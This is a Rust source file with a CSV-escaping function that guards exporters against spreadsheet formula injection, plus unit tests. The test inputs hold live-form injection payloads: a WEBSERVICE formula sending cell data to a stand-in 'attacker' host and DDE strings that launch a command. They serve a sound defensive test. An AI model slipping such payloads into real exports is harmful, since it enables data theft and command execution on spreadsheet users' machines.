//! CSV cell escaping shared by every exporter.

/// Escapes one CSV cell so spreadsheet apps treat it as data, not a formula.
///
/// Cells that start with a formula trigger (`=`, `+`, `-`, `@`) or with a
/// control character that spreadsheet importers ignore before the trigger
/// (`\t`, `\r`, `\n`) are prefixed with a single quote. The value is then
/// quoted as usual when it contains a comma, quote or line break.
pub fn csv_cell(value: &str) -> String {
    let needs_prefix = value
        .chars()
        .next()
        .map(|c| matches!(c, '=' | '+' | '-' | '@' | '\t' | '\r' | '\n'))
        .unwrap_or(false);
    let guarded = if needs_prefix {
        format!("'{value}")
    } else {
        value.to_string()
    };
    if guarded.contains(',')
        || guarded.contains('"')
        || guarded.contains('\n')
        || guarded.contains('\r')
        || guarded.contains('\t')
    {
        format!("\"{}\"", guarded.replace('"', "\"\""))
    } else {
        guarded
    }
}

#[cfg(test)]
mod tests {
    use super::csv_cell;

    #[test]
    fn formula_triggers_are_prefixed_with_a_quote() {
        for value in [
            "=WEBSERVICE(\"http://attacker/?x=\"&A1)",
            "+cmd|' /C calc'!A0",
            "-2+3+cmd|' /C calc'!A0",
            "@SUM(1+1)*cmd|' /C calc'!A0",
            "\t=1+1",
            "\r=1+1",
            "\n=1+1",
        ] {
            let cell = csv_cell(value);
            assert!(
                cell.starts_with('\'') || cell.starts_with("\"'"),
                "cell was not guarded: {cell:?}"
            );
        }
    }

    #[test]
    fn plain_values_keep_their_text() {
        assert_eq!(csv_cell("plain"), "plain");
        assert_eq!(csv_cell("flag{abc_123}"), "flag{abc_123}");
        assert_eq!(csv_cell("C:\\Users\\a.txt"), "C:\\Users\\a.txt");
    }

    #[test]
    fn quoting_and_utf8_stay_valid() {
        assert_eq!(csv_cell("a,b"), "\"a,b\"");
        assert_eq!(csv_cell("say \"hi\""), "\"say \"\"hi\"\"\"");
        assert_eq!(csv_cell("line1\nline2"), "\"line1\nline2\"");
        assert_eq!(csv_cell("نص عربي"), "نص عربي");
        assert_eq!(csv_cell("=1,2"), "\"'=1,2\"");
    }
}
